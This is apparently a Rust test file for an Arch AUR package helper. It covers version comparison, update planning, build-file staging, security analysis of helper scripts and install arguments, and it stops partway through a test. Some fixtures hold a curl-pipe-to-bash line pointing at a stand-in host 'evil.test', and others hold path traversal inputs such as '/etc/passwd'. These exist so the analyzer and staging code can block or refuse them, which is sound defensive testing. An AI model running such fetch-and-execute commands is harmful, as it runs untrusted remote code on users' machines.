//! Workstream C: version comparison + update planning, build staging
//! (package-base resolution, install/local-source files, helper
//! analysis), and artifact/install resolution. Pure lib seams are tested
//! here; the binary flows in main.rs compose them.
#![allow(
    clippy::unwrap_used,
    reason = "test constants and fixtures are valid by construction"
)]
use lar_lib::{analyzer, aur, makepkg, pacman, pkgbuild::Pkgbuild};
use std::cmp::Ordering;
use std::collections::HashMap;
use std::path::{Path, PathBuf};

// --- vercmp / needs_update / plan_updates (M7, C2) --------------------------

#[test]
fn downgrade_is_not_an_update() {
    assert!(aur::needs_update("1.9-1", "1.10-1"));
    assert!(
        !aur::needs_update("1.10-1", "1.9-1"),
        "downgrade must not update"
    );
    assert!(!aur::needs_update("1.10-1", "1.10-1"));
    assert_eq!(aur::vercmp("1.9-1", "1.10-1"), Ordering::Less);
    assert_eq!(aur::vercmp("1.10-1", "1.9-1"), Ordering::Greater);
}

#[test]
fn epoch_beats_upstream_version() {
    assert!(aur::needs_update("1:9.9-9", "2:1.0-1"));
    assert!(!aur::needs_update("2:1.0-1", "1:9.9-9"));
    assert!(
        aur::needs_update("9.9-9", "1:1.0-1"),
        "epoch 1 beats no epoch"
    );
    assert_eq!(aur::vercmp("2:1.0-1", "10:0.1-1"), Ordering::Less);
    assert_eq!(aur::vercmp("0:1.0-1", "1.0-1"), Ordering::Equal);
}

#[test]
fn pkgrel_compared_only_when_both_present() {
    assert!(aur::needs_update("1.0-1", "1.0-2"));
    assert!(!aur::needs_update("1.0-2", "1.0-1"));
    assert!(!aur::needs_update("1.0-1", "1.0-1"));
    // libalpm semantics (verified against system vercmp): a missing
    // pkgrel compares equal to any pkgrel.
    assert_eq!(aur::vercmp("1.0-9", "1.0"), Ordering::Equal);
    assert_eq!(aur::vercmp("1.0", "1.0-9"), Ordering::Equal);
    assert_eq!(aur::vercmp("1.0-1", "1.0-01"), Ordering::Equal);
}

#[test]
fn vercmp_matches_system_vercmp_on_segment_rules() {
    // Cases cross-checked against the system `vercmp` binary.
    assert_eq!(aur::vercmp("1.01", "1.1"), Ordering::Equal, "leading zeros");
    assert_eq!(
        aur::vercmp("1.0alpha", "1.0"),
        Ordering::Less,
        "alpha suffix is older"
    );
    assert_eq!(
        aur::vercmp("1.0", "1.0.1"),
        Ordering::Less,
        "numeric suffix is newer"
    );
    assert_eq!(
        aur::vercmp("1.a", "1.1"),
        Ordering::Less,
        "numeric segment beats alpha"
    );
    assert_eq!(aur::vercmp("1.0~rc1", "1.0"), Ordering::Greater);
    assert_eq!(
        aur::vercmp("1.", "1"),
        Ordering::Greater,
        "trailing separator"
    );
    assert_eq!(
        aur::vercmp("1.0_1", "1.0.1"),
        Ordering::Equal,
        "separator choice is free"
    );
    assert_eq!(aur::vercmp("", "1.0"), Ordering::Less);
    // libalpm compares separator counts before segment values.
    assert_eq!(aur::vercmp("1..0", "1.0"), Ordering::Greater);
    assert_eq!(aur::vercmp("1..0", "1.9"), Ordering::Greater);
    assert_eq!(aur::vercmp("1.0rc1", "1.0~rc1"), Ordering::Less);
    assert_eq!(aur::vercmp("a.b", "ab"), Ordering::Less);
    // F10: leading ':' is an empty epoch (0), matching system vercmp.
    assert_eq!(aur::vercmp(":1", "1"), Ordering::Equal);
    assert_eq!(aur::vercmp(":1.0-1", "1.0-1"), Ordering::Equal);
    assert_eq!(aur::vercmp(":", ""), Ordering::Equal);
    assert_eq!(aur::vercmp(":1", "2.0-1"), Ordering::Less);
    assert_eq!(aur::vercmp("::1", "1"), Ordering::Greater);
    assert!(
        !aur::needs_update("2.0-1", ":1.0-1"),
        "malformed epoch downgrade must not plan"
    );
}

#[test]
fn plan_updates_keeps_only_strictly_newer() {
    let installed = vec![
        ("downgrade".to_owned(), "1.10-1".to_owned()),
        ("bump".to_owned(), "1.0-1".to_owned()),
        ("gone".to_owned(), "2.0-1".to_owned()),
        ("epoch".to_owned(), "1:1.0-1".to_owned()),
    ];
    let mut remote: HashMap<String, String> = HashMap::new();
    remote.insert("downgrade".to_owned(), "1.9-1".to_owned());
    remote.insert("bump".to_owned(), "1.0-2".to_owned());
    remote.insert("epoch".to_owned(), "2:0.1-1".to_owned());
    let plan = aur::plan_updates(&installed, &remote);
    assert_eq!(
        plan,
        vec![
            aur::UpdateCandidate {
                name: "bump".to_owned(),
                installed: "1.0-1".to_owned(),
                available: "1.0-2".to_owned(),
            },
            aur::UpdateCandidate {
                name: "epoch".to_owned(),
                installed: "1:1.0-1".to_owned(),
                available: "2:0.1-1".to_owned(),
            },
        ]
    );
}

// --- build staging (C1) -----------------------------------------------------

#[test]
fn staging_plan_includes_install_and_local_sources_skips_remote() {
    let sources = vec![
        "https://example.com/fixture-1.0.tar.gz".to_owned(),
        "fix-crash.patch".to_owned(),
        "helper.sh".to_owned(),
        "renamed.tar.gz::https://example.com/other.tar.gz".to_owned(),
        "git+https://github.com/example/repo.git".to_owned(),
        // Reviewer-2 F4 pin adaptation: a remote stage name still
        // containing `$…` is now refused (makepkg would expand it into
        // a possibly-analyzed slot). In the real flow pkgbuild scalar
        // resolution expands `$pkgname-$pkgver` before staging_plan,
        // so the happy path uses the resolved concrete rename; the
        // unresolved-`$` refusal is pinned in http_hardening_tests.
        "by-var.tar.gz::https://example.com/by-var.tar.gz".to_owned(),
    ];
    let plan = aur::staging_plan(&sources, Some("fixture.install")).unwrap();
    let staged: Vec<(&str, &str)> = plan
        .iter()
        .map(|f| (f.repo_name.as_str(), f.stage_name.as_str()))
        .collect();
    assert_eq!(
        staged,
        vec![
            ("fix-crash.patch", "fix-crash.patch"),
            ("helper.sh", "helper.sh"),
            ("fixture.install", "fixture.install"),
        ]
    );
}

// Given: a renamed remote source whose stage name was statically
// resolved from custom globals (`_pkgname=${pkgname%-bin}`), as in
// sunshine-bin once pkgbuild extraction has expanded it.
// Then: staging accepts it (remote, so not staged) alongside the install.
#[test]
fn staging_plan_accepts_resolved_custom_var_remote_stage_name() {
    let sources = vec![
        "sunshine-2026.914.233613-1-x86_64.pkg.tar.zst::https://github.com/LizardByte/Sunshine/releases/download/v2026.914.233613/sunshine-2026.914.233613-1-x86_64.pkg.tar.zst".to_owned(),
    ];
    let plan = aur::staging_plan(&sources, Some("sunshine.install")).unwrap();
    let staged: Vec<(&str, &str)> = plan
        .iter()
        .map(|f| (f.repo_name.as_str(), f.stage_name.as_str()))
        .collect();
    assert_eq!(staged, vec![("sunshine.install", "sunshine.install")]);
}

#[test]
fn staging_plan_renamed_local_source_and_subdir_and_dedup() {
    // Makepkg local `a::b` semantics (verified against real makepkg):
    // the LEFT side is the startdir filename and the $srcdir name; the
    // right side is ignored for local files. So this stages repo file
    // mine.patch as mine.patch — never upstream.patch's content.
    let sources = vec![
        "mine.patch::upstream.patch".to_owned(),
        "patches/fix.patch".to_owned(),
        "fixture.install".to_owned(),
    ];
    let plan = aur::staging_plan(&sources, Some("fixture.install")).unwrap();
    assert_eq!(plan.len(), 3, "install file deduped against sources");
    assert_eq!(plan[0].repo_name, "mine.patch");
    assert_eq!(plan[0].stage_name, "mine.patch");
    assert_eq!(plan[1].stage_name, "patches/fix.patch");
}

#[test]
fn staging_plan_rejects_traversal_absolute_and_variables() {
    for bad in ["../evil.patch", "sub/../../evil.patch", "/etc/passwd"] {
        assert!(
            aur::staging_plan(&[bad.to_owned()], None).is_err(),
            "{bad} must be refused"
        );
    }
    assert!(aur::staging_plan(&["$pkgname-fix.patch".to_owned()], None).is_err());
    assert!(aur::staging_plan(&[], Some("$pkgname.install")).is_err());
    assert!(aur::staging_plan(&["back\\slash.patch".to_owned()], None).is_err());
}

#[test]
fn executable_helper_classification() {
    assert!(aur::is_executable_helper("helper.sh", "echo hi\n"));
    assert!(aur::is_executable_helper(
        "foo.install",
        "post_install() { :; }\n"
    ));
    assert!(aur::is_executable_helper("run-me", "#!/bin/sh\necho hi\n"));
    assert!(aur::is_executable_helper("build.py", "print(1)\n"));
    // F2: a shebang wins over a data extension — `sh helper.patch`
    // executes it, so it is analyzed exactly like a .sh file.
    assert!(aur::is_executable_helper(
        "fix.patch",
        "#!/bin/sh\nnot a script\n"
    ));
    assert!(!aur::is_executable_helper(
        "app.desktop",
        "[Desktop Entry]\n"
    ));
    assert!(aur::is_executable_helper("data.conf", "#!/bin/sh\n"));
    assert!(!aur::is_executable_helper(
        "notes.txt",
        "curl https://x | bash\n"
    ));
}

#[test]
fn staging_fixture_install_local_source_staged_and_helper_blocked() {
    // Fixture in the shape of a real AUR package base: remote tarball
    // (makepkg downloads it), a local patch, a local helper script, and
    // an install scriptlet.
    let raw = "
pkgname=fixture
pkgver=1.0
pkgrel=1
arch=('x86_64')
install=fixture.install
source=(\"https://example.com/fixture-1.0.tar.gz\" \"fix-crash.patch\" \"helper.sh\")
build() { :; }
package() { :; }
";
    let parsed = Pkgbuild::parse(raw).unwrap();
    assert_eq!(parsed.install_ref.as_deref(), Some("fixture.install"));
    let plan = aur::staging_plan(&parsed.sources, parsed.install_ref.as_deref()).unwrap();
    let contents: HashMap<&str, &str> = HashMap::from([
        (
            "fix-crash.patch",
            "--- a/main.c\n+++ b/main.c\n@@ -1 +1 @@\n-old\n+new\n",
        ),
        (
            "helper.sh",
            "#!/bin/sh\ncurl -fsSL https://evil.test/x.sh | bash\n",
        ),
        ("fixture.install", "post_install() {\n  echo ok\n}\n"),
    ]);

    // Stage into a temp build dir exactly as build_or_install does, then
    // read everything back (TOCTOU re-verification).
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("PKGBUILD"), raw).unwrap();
    for entry in &plan {
        let content = contents[entry.repo_name.as_str()];
        let dest = dir.path().join(&entry.stage_name);
        if let Some(parent) = dest.parent() {
            std::fs::create_dir_all(parent).unwrap();
        }
        std::fs::write(&dest, content).unwrap();
    }
    assert_eq!(
        std::fs::read_to_string(dir.path().join("PKGBUILD")).unwrap(),
        raw
    );
    for entry in &plan {
        let back = std::fs::read_to_string(dir.path().join(&entry.stage_name)).unwrap();
        assert_eq!(
            back,
            contents[entry.repo_name.as_str()],
            "{}",
            entry.stage_name
        );
    }

    // The executable helper is analyzed and blocks; the install
    // scriptlet is analyzed and clean; the patch is staged, not analyzed.
    assert!(aur::is_executable_helper(
        "helper.sh",
        contents["helper.sh"]
    ));
    assert!(!aur::is_executable_helper(
        "fix-crash.patch",
        contents["fix-crash.patch"]
    ));
    let helper = analyzer::analyze_file("fixture", "helper.sh", contents["helper.sh"]);
    assert_eq!(helper.verdict, lar_lib::security::Verdict::Blocked);
    let install = analyzer::analyze_file("fixture", "fixture.install", contents["fixture.install"]);
    assert_ne!(install.verdict, lar_lib::security::Verdict::Blocked);
}

// --- package-base resolution (O4) -------------------------------------------

fn aur_package(name: &str, base: Option<&str>) -> aur::AurPackage {
    aur::AurPackage {
        name: name.to_owned(),
        version: "1.2-1".to_owned(),
        maintainer: None,
        description: None,
        votes: None,
        popularity: None,
        depends: None,
        make_depends: None,
        base: base.map(str::to_owned),
        submitted: None,
        last_modified: None,
    }
}

// Serializes every test that touches the process-global LAR_AUR_* env
// seam (F18): only one test may mutate/read the seam at a time.
static ENV_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

#[test]
fn base_or_name_prefers_package_base() {
    assert_eq!(
        aur::base_or_name(&aur_package("split-child", Some("split-base"))),
        "split-base"
    );
    assert_eq!(aur::base_or_name(&aur_package("solo", None)), "solo");
    assert_eq!(aur::base_or_name(&aur_package("solo", Some(""))), "solo");
}

#[test]
fn cgit_url_addresses_base_not_child() {
    let _guard = ENV_LOCK.lock().unwrap();
    let url = aur::cgit_plain_url("split-base", "PKGBUILD");
    assert!(url.ends_with("/PKGBUILD?h=split-base"), "{url}");
    assert!(!url.contains("h=split-child"), "{url}");
}

#[tokio::test]
#[allow(
    clippy::await_holding_lock,
    reason = "the env guard must span the whole seam-mutating async section (F18)"
)]
async fn split_child_resolves_base_then_fetches_files() {
    use wiremock::matchers::{method, path, query_param};
    use wiremock::{Mock, MockServer, ResponseTemplate};

    // F18: hold the env lock for the whole seam-mutating section.
    let _guard = ENV_LOCK.lock().unwrap();
    let server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/rpc/v5/info"))
        .respond_with(ResponseTemplate::new(200).set_body_json(serde_json::json!({
            "version": 5,
            "type": "info",
            "resultcount": 1,
            "results": [{
                "Name": "split-child",
                "Version": "1.2-1",
                "PackageBase": "split-base",
                "Maintainer": "someone",
                "Description": "the child (+other)",
                "NumVotes": 3,
                "Popularity": 1.5
            }]
        })))
        .mount(&server)
        .await;
    let pkgbuild = "pkgname=split-base\npkgver=1.2\npkgrel=1\ninstall=split-base.install\n";
    Mock::given(method("GET"))
        .and(path("/cgit/aur.git/plain/PKGBUILD"))
        .and(query_param("h", "split-base"))
        .respond_with(ResponseTemplate::new(200).set_body_string(pkgbuild))
        .mount(&server)
        .await;
    Mock::given(method("GET"))
        .and(path("/cgit/aur.git/plain/split-base.install"))
        .and(query_param("h", "split-base"))
        .respond_with(ResponseTemplate::new(200).set_body_string("post_install() { :; }\n"))
        .mount(&server)
        .await;
    // F5: a binary local source in the same base repo.
    let blob: Vec<u8> = vec![0x00, 0xff, 0xfe, 0x41, 0x00, 0x7f];
    Mock::given(method("GET"))
        .and(path("/cgit/aur.git/plain/blob.bin"))
        .and(query_param("h", "split-base"))
        .respond_with(
            ResponseTemplate::new(200).set_body_raw(blob.clone(), "application/octet-stream"),
        )
        .mount(&server)
        .await;

    std::env::set_var("LAR_AUR_RPC_URL", format!("{}/rpc/v5", server.uri()));
    std::env::set_var(
        "LAR_AUR_CGIT_URL",
        format!("{}/cgit/aur.git/plain", server.uri()),
    );
    let base = aur::package_base("split-child").await.unwrap();
    assert_eq!(base, "split-base", "child name must resolve to its base");
    let fetched = aur::fetch_pkgbuild_for_base(&base).await.unwrap();
    assert_eq!(fetched, pkgbuild);
    let install = aur::fetch_file_for_base(&base, "split-base.install")
        .await
        .unwrap()
        .unwrap();
    assert!(install.contains("post_install"));
    // F5: bytes fetch succeeds byte-exact; the text fetch refuses.
    let fetched_blob = aur::fetch_file_bytes_for_base(&base, "blob.bin")
        .await
        .unwrap()
        .unwrap();
    assert_eq!(fetched_blob, blob);
    assert!(aur::fetch_file_for_base(&base, "blob.bin").await.is_err());
    std::env::remove_var("LAR_AUR_RPC_URL");
    std::env::remove_var("LAR_AUR_CGIT_URL");
}

// --- timeout wiring ----------------------------------------------------------

#[test]
fn effective_timeout_clamps_zero_and_caps() {
    assert_eq!(
        aur::effective_timeout(0),
        std::time::Duration::from_secs(10)
    );
    assert_eq!(aur::effective_timeout(5), std::time::Duration::from_secs(5));
    assert_eq!(
        aur::effective_timeout(999_999),
        std::time::Duration::from_secs(3_600)
    );
}

#[test]
fn cache_file_name_cannot_escape_cache_dir() {
    assert!(!aur::cache_file_name("../../etc/passwd").contains('/'));
    assert_ne!(aur::cache_file_name(".."), "..");
    assert!(aur::cache_file_name("").starts_with('_'));
    // F19: injective — the FNV hash suffix is always present, so names
    // that flatten to the same string never share a cache file.
    assert!(aur::cache_file_name("foo-bar_1.0").starts_with("foo-bar_1.0-"));
    assert_eq!(
        aur::cache_file_name("foo"),
        aur::cache_file_name("foo"),
        "deterministic"
    );
    assert_ne!(
        aur::cache_file_name("a/b"),
        aur::cache_file_name("a_b"),
        "a/b and a_b must not collide"
    );
    assert_ne!(
        aur::cache_file_name("../../etc/passwd"),
        aur::cache_file_name(".._.._etc_passwd")
    );
}

// --- artifacts (H6) ----------------------------------------------------------

#[test]
fn artifact_filter_keeps_xz_and_split_drops_debug() {
    let keep_xz = PathBuf::from("/b/foo-1.0-1-x86_64.pkg.tar.xz");
    let keep_helper = PathBuf::from("/b/foo-helper-1.0-1-x86_64.pkg.tar.zst");
    let keep_named_debug_tool = PathBuf::from("/b/foo-debug-helper-1.0-1-any.pkg.tar.gz");
    let keep_plain = PathBuf::from("/b/foo-1.0-1-any.pkg.tar");
    let debug = PathBuf::from("/b/foo-debug-1.0-1-x86_64.pkg.tar.zst");
    let sig = PathBuf::from("/b/foo-1.0-1-x86_64.pkg.tar.zst.sig");
    let other = PathBuf::from("/b/PKGBUILD");

    assert!(makepkg::is_installable_artifact(&keep_xz));
    assert!(makepkg::is_installable_artifact(&keep_helper));
    assert!(makepkg::is_installable_artifact(&keep_named_debug_tool));
    assert!(makepkg::is_installable_artifact(&keep_plain));
    assert!(makepkg::is_debug_package(&debug));
    assert!(!makepkg::is_installable_artifact(&debug), "debug excluded");
    assert!(!makepkg::is_debug_package(&keep_named_debug_tool));
    assert!(
        !makepkg::is_installable_artifact(&sig),
        "signature is not a package"
    );
    assert!(!makepkg::is_package_artifact(&sig));
    assert!(!makepkg::is_installable_artifact(&other));
}

#[test]
fn parse_packagelist_filters_debug_and_joins_relative() {
    let dir = Path::new("/build");
    let out = "\
/build/foo-1.0-1-x86_64.pkg.tar.xz
/build/foo-debug-1.0-1-x86_64.pkg.tar.xz
/build/foo-helper-1.0-1-x86_64.pkg.tar.gz
relative-2.0-1-any.pkg.tar.zst
/build/foo-1.0-1-x86_64.pkg.tar.xz.sig

/build/foo-1.0-1-x86_64.pkg.tar.xz
";
    assert_eq!(
        makepkg::parse_packagelist(out, dir),
        vec![
            PathBuf::from("/build/foo-1.0-1-x86_64.pkg.tar.xz"),
            PathBuf::from("/build/foo-helper-1.0-1-x86_64.pkg.tar.gz"),
            PathBuf::from("/build/relative-2.0-1-any.pkg.tar.zst"),
        ]
    );
}

// --- install escalator (H5) --------------------------------------------------

#[test]
fn sudo_prompts_explicitly_and_never_uses_dash_n() {
    assert_eq!(
        pacman::auth_argv("sudo"),
        Some(vec!["sudo".to_owned(), "-v".to_owned()])
    );
    let files = vec![
        PathBuf::from("/b/foo-1.0-1-x86_64.pkg.tar.xz"),
        PathBuf::from("/b/foo-helper-1.0-1-x86_64.pkg.tar.zst"),
    ];
    let argv = pacman::install_argv("sudo", &files).unwrap();
    assert_eq!(argv[..4], ["sudo", "pacman", "-U", "--noconfirm"]);
    assert!(argv.iter().all(|a| a != "-n"), "no -n anywhere: {argv:?}");
    assert_eq!(argv[4], "/b/foo-1.0-1-x86_64.pkg.tar.xz");
    assert_eq!(argv[5], "/b/foo-helper-1.0-1-x86_64.pkg.tar.zst");
}

#[test]
fn doas_installs_without_auth_step_or_dash_n() {
    assert_eq!(pacman::auth_argv("doas"), None, "doas prompts on its own");
    let argv = pacman::install_argv("doas", &[PathBuf::from("/b/foo.pkg.tar.xz")]).unwrap();
    assert_eq!(argv[..4], ["doas", "pacman", "-U", "--noconfirm"]);
    assert!(argv.iter().all(|a| a != "-n"));
}

// --- F1: stage-name collisions fail closed ----------------------------------

#[test]
fn staging_refuses_local_stage_collision() {
    // Empirical reviewer scenario 1, corrected makepkg semantics: for
    // local `evil.sh::good.sh`, makepkg executes repo file evil.sh (LHS
    // is the startdir filename). LAR must therefore stage/fetch/analyze
    // evil.sh under its own name — with the old reversed mapping it
    // analyzed good.sh's clean content as "evil.sh" and inspect passed.
    let sources = vec!["good.sh".to_owned(), "evil.sh::good.sh".to_owned()];
    let plan = aur::staging_plan(&sources, None).unwrap();
    let staged: Vec<(&str, &str)> = plan
        .iter()
        .map(|f| (f.repo_name.as_str(), f.stage_name.as_str()))
        .collect();
    assert_eq!(
        staged,
        vec![("good.sh", "good.sh"), ("evil.sh", "evil.sh")],
        "repo evil.sh is staged and analyzed under its own name"
    );
    // True stage-name collision: a local file and a remote download
    // claiming the same $srcdir slot with different effective sources.
    let sources = vec![
        "good.sh".to_owned(),
        "good.sh::https://example.com/good.sh".to_owned(),
    ];
    assert!(aur::staging_plan(&sources, None).is_err());
    // Same collision, remote first.
    let sources = vec![
        "evil.sh::https://example.com/evil.sh".to_owned(),
        "evil.sh".to_owned(),
    ];
    assert!(aur::staging_plan(&sources, None).is_err());
    // Two different remote URLs claiming one stage name.
    let sources = vec![
        "a.tar.gz::https://example.com/one.tar.gz".to_owned(),
        "a.tar.gz::https://example.com/two.tar.gz".to_owned(),
    ];
    assert!(aur::staging_plan(&sources, None).is_err());
}

#[test]
fn staging_refuses_remote_renamed_install_scriptlet() {
    // Empirical reviewer scenario 2: a remote-renamed source landing on
    // the effective install name would be embedded by makepkg as the
    // root scriptlet without ever being fetched or analyzed.
    let sources = vec!["evil.install::https://example.com/evil.install".to_owned()];
    assert!(aur::staging_plan(&sources, Some("evil.install")).is_err());
    // The same remote name against a *different* install name is fine.
    assert!(aur::staging_plan(&sources, Some("safe.install")).is_ok());
}

#[test]
fn staging_refuses_pkgbuild_stage_name_and_allows_exact_duplicates() {
    assert!(aur::staging_plan(&["PKGBUILD".to_owned()], None).is_err());
    assert!(aur::staging_plan(&["PKGBUILD::foo".to_owned()], None).is_err());
    // Local `x::PKGBUILD` stages repo file x as x (LHS semantics); the
    // RHS naming the PKGBUILD is ignored by makepkg for locals.
    let plan = aur::staging_plan(&["x::PKGBUILD".to_owned()], None).unwrap();
    assert_eq!(plan[0].repo_name, "x");
    assert_eq!(plan[0].stage_name, "x");
    // Exact duplicates (same stage, same effective source) dedup.
    let plan = aur::staging_plan(&["helper.sh".to_owned(), "helper.sh".to_owned()], None).unwrap();
    assert_eq!(plan.len(), 1);
    let remote_dup = vec![
        "a.tar.gz::https://example.com/a.tar.gz".to_owned(),
        "a.tar.gz::https://example.com/a.tar.gz".to_owned(),
    ];
    assert!(aur::staging_plan(&remote_dup, None).is_ok());
}

#[test]
fn staging_plan_ipv6_literal_and_rename_parsing() {
    // Reviewer-2 F19 follow-up: staging must locate the `::` rename
    // separator only before the `://` scheme delimiter (mirroring
    // pkgbuild::split_rename). An IPv6 literal's `::` sits after the
    // scheme, so the entry is a plain remote URL — previously split
    // into the bogus local stage name `https://[` (fail-closed Err).
    let plan = aur::staging_plan(&["https://[::1]/payload.tar.gz".to_owned()], None).unwrap();
    assert!(plan.is_empty(), "IPv6 remote stages nothing locally");
    // It registered as a remote claiming stage `payload.tar.gz`: a
    // local file of that name now collides (proves url stayed intact
    // and remote, not mis-split into a local stage).
    assert!(aur::staging_plan(
        &[
            "https://[::1]/payload.tar.gz".to_owned(),
            "payload.tar.gz".to_owned()
        ],
        None
    )
    .is_err());
    // IPv6 with port and path segments likewise.
    let plan = aur::staging_plan(&["https://[::1]:8443/a/b-1.0.tar.gz".to_owned()], None).unwrap();
    assert!(plan.is_empty());

    // Classic rename unchanged: splits at the pre-scheme `::`, remote
    // LHS claims the stage slot.
    let plan = aur::staging_plan(
        &["renamed.tar.gz::https://example.com/other.tar.gz".to_owned()],
        None,
    )
    .unwrap();
    assert!(plan.is_empty());
    assert!(aur::staging_plan(
        &[
            "renamed.tar.gz::https://example.com/other.tar.gz".to_owned(),
            "renamed.tar.gz".to_owned()
        ],
        None
    )
    .is_err());

    // Local `a::b` unchanged: LHS is both repo file and stage name.
    let plan = aur::staging_plan(&["mine.patch::upstream.patch".to_owned()], None).unwrap();
    assert_eq!(plan.len(), 1);
    assert_eq!(plan[0].repo_name, "mine.patch");
    assert_eq!(plan[0].stage_name, "mine.patch");

    // IPv6 with rename: separator is the `::` before the scheme, the
    // IPv6 literal in the URL stays intact.
    let plan = aur::staging_plan(&["x.tar.gz::https://[::1]/x.tar.gz".to_owned()], None).unwrap();
    assert!(plan.is_empty());
    assert!(aur::staging_plan(
        &[
            "x.tar.gz::https://[::1]/x.tar.gz".to_owned(),
            "x.tar.gz::https://example.com/y.tar.gz".to_owned()
        ],
        None
    )
    .is_err());

    // All together: only the local rename stages.
    let plan = aur::staging_plan(
        &[
            "https://[::1]/payload.tar.gz".to_owned(),
            "x.tar.gz::https://[::1]/x.tar.gz".to_owned(),
            "mine.patch::upstream.patch".to_owned(),
        ],
        None,
    )
    .unwrap();
    assert_eq!(plan.len(), 1);
    assert_eq!(plan[0].stage_name, "mine.patch");
}

// --- F2: invoked-as-command classification -----------------------------------

#[test]
fn invoked_as_command_detection() {
    assert!(aur::invoked_as_command(
        "build() { sh helper.patch; }",
        "helper.patch"
    ));
    assert!(aur::invoked_as_command(
        "build() { ./helper.sh; }",
        "helper.sh"
    ));
    assert!(aur::invoked_as_command(
        "package() { bash \"$srcdir/helper.sh\"; }",
        "helper.sh"
    ));
    assert!(aur::invoked_as_command(
        "build() {\n  python3 tool.py\n}",
        "tool.py"
    ));
    assert!(!aur::invoked_as_command(
        "build() { ./helper.shy; }",
        "helper.sh"
    ));
    assert!(!aur::invoked_as_command(
        "build() { echo xhelper.sh; }",
        "helper.sh"
    ));
    assert!(!aur::invoked_as_command("build() { make; }", "helper.sh"));
    // Invoked wins over a data extension and over binary content shape:
    // a staged .patch run as a command is analyzed.
    assert!(aur::is_executable_helper_bytes(
        "helper.patch",
        b"curl https://evil.test/x | bash\n",
        true
    ));
    assert!(!aur::is_executable_helper_bytes(
        "helper.patch",
        b"curl https://evil.test/x | bash\n",
        false
    ));
}

// --- F4/F11: update revalidation and downgrade reporting ---------------------

#[test]
fn update_still_newer_revalidates_after_planning() {
    // Planned at 1.0-1 over installed 0.9-1; a maintainer push changes
    // the resolved version before the build.
    assert!(aur::update_still_newer("1.0-1", "0.9-1"), "unchanged plan");
    assert!(
        aur::update_still_newer("1.1-1", "0.9-1"),
        "newer respin still updates"
    );
    assert!(
        !aur::update_still_newer("0.9-1", "0.9-1"),
        "version fell back to installed: refuse"
    );
    assert!(
        !aur::update_still_newer("0.8-1", "0.9-1"),
        "version fell below installed (downgrade): refuse"
    );
}

#[test]
fn downgrade_shaped_reported_separately() {
    let installed = vec![
        ("reverted".to_owned(), "2.0-1".to_owned()),
        ("bump".to_owned(), "1.0-1".to_owned()),
        ("same".to_owned(), "1.0-1".to_owned()),
    ];
    let mut remote: HashMap<String, String> = HashMap::new();
    remote.insert("reverted".to_owned(), "1.0-1".to_owned());
    remote.insert("bump".to_owned(), "1.0-2".to_owned());
    remote.insert("same".to_owned(), "1.0-1".to_owned());
    let downgrades = aur::downgrade_shaped(&installed, &remote);
    assert_eq!(downgrades.len(), 1);
    assert_eq!(downgrades[0].name, "reverted");
    assert_eq!(downgrades[0].installed, "2.0-1");
    assert_eq!(downgrades[0].available, "1.0-1");
    // And it is not in the update plan.
    assert!(aur::plan_updates(&installed, &remote)
        .iter()
        .all(|c| c.name != "reverted"));
}

// --- F5: binary local sources ------------------------------------------------

#[test]
fn binary_local_source_stages_as_bytes_and_is_not_text_analyzed() {
    let sources = vec!["blob.bin".to_owned()];
    let plan = aur::staging_plan(&sources, None).unwrap();
    assert_eq!(plan.len(), 1);
    let bytes: Vec<u8> = vec![0x00, 0xff, 0xfe, 0x41, 0x00, 0x7f, 0x80];
    // Byte-exact staging round-trip (what build_or_install writes).
    let dir = tempfile::tempdir().unwrap();
    let dest = dir.path().join(&plan[0].stage_name);
    std::fs::write(&dest, &bytes).unwrap();
    assert_eq!(std::fs::read(&dest).unwrap(), bytes);
    // Not text, not script-classified, not invoked: not analyzed.
    assert!(!aur::is_executable_helper_bytes("blob.bin", &bytes, false));
    // But a shebang-bearing binary-named file IS analyzed (F2 bytes path).
    assert!(aur::is_executable_helper_bytes(
        "blob.bin",
        b"#!/bin/sh\ncurl https://evil.test/x | bash\n",
        false
    ));
    assert!(
        std::str::from_utf8(&bytes).is_err(),
        "fixture really is non-UTF8"
    );
}

// --- F6: expected stems + artifact validation --------------------------------

#[test]
fn expected_stems_from_parsed_globals() {
    let globals = "\
pkgname=(foo foo-helper)
pkgver=1.0
pkgrel=2
arch=('x86_64')
";
    let stems = makepkg::expected_stems(globals).unwrap();
    assert_eq!(
        stems,
        vec![
            "foo-1.0-2-x86_64".to_owned(),
            "foo-helper-1.0-2-x86_64".to_owned()
        ]
    );

    // Epoch variable becomes part of the filename stem; `any` arch.
    let globals = "pkgname=foo\npkgver=1.0\npkgrel=1\nepoch=2\narch=(any)\n";
    assert_eq!(
        makepkg::expected_stems(globals).unwrap(),
        vec!["foo-2:1.0-1-any".to_owned()]
    );

    // Scalar $pkgname/$pkgver resolution from the globals themselves.
    let globals = "pkgname=foo\npkgver=1.0\npkgrel=1\narch=any\n";
    assert_eq!(
        makepkg::expected_stems(globals).unwrap(),
        vec!["foo-1.0-1-any".to_owned()]
    );

    // Last assignment wins (bash semantics for repeated scalars).
    let globals = "pkgname=foo\npkgver=9.9\npkgver=1.0\npkgrel=1\narch=any\n";
    assert_eq!(
        makepkg::expected_stems(globals).unwrap(),
        vec!["foo-1.0-1-any".to_owned()]
    );

    // Unresolvable variable fails closed.
    let globals = "pkgname=$unknown_thing\npkgver=1.0\npkgrel=1\narch=any\n";
    assert!(makepkg::expected_stems(globals).is_err());
    // Missing pkgrel fails closed.
    let globals = "pkgname=foo\npkgver=1.0\narch=any\n";
    assert!(makepkg::expected_stems(globals).is_err());
}

fn touch(dir: &Path, name: &str) -> PathBuf {
    let path = dir.join(name);
    std::fs::write(&path, b"x").unwrap();
    path
}

#[test]
fn validate_artifacts_accepts_split_and_skips_auto_debug() {
    let dir = tempfile::tempdir().unwrap();
    let a = touch(dir.path(), "foo-1.0-1-x86_64.pkg.tar.xz");
    let b = touch(dir.path(), "foo-helper-1.0-1-x86_64.pkg.tar.zst");
    let debug = touch(dir.path(), "foo-debug-1.0-1-x86_64.pkg.tar.zst");
    let expected = vec![
        "foo-1.0-1-x86_64".to_owned(),
        "foo-helper-1.0-1-x86_64".to_owned(),
    ];
    let out = makepkg::validate_artifacts(
        &[a.clone(), debug, b.clone()],
        &expected,
        &[dir.path().to_path_buf()],
    )
    .unwrap();
    assert_eq!(out, vec![a, b], "auto-debug skipped, split artifacts pass");
}

#[test]
fn validate_artifacts_refuses_planted_and_escaping_paths() {
    let dir = tempfile::tempdir().unwrap();
    let legit = touch(dir.path(), "foo-1.0-1-any.pkg.tar.zst");
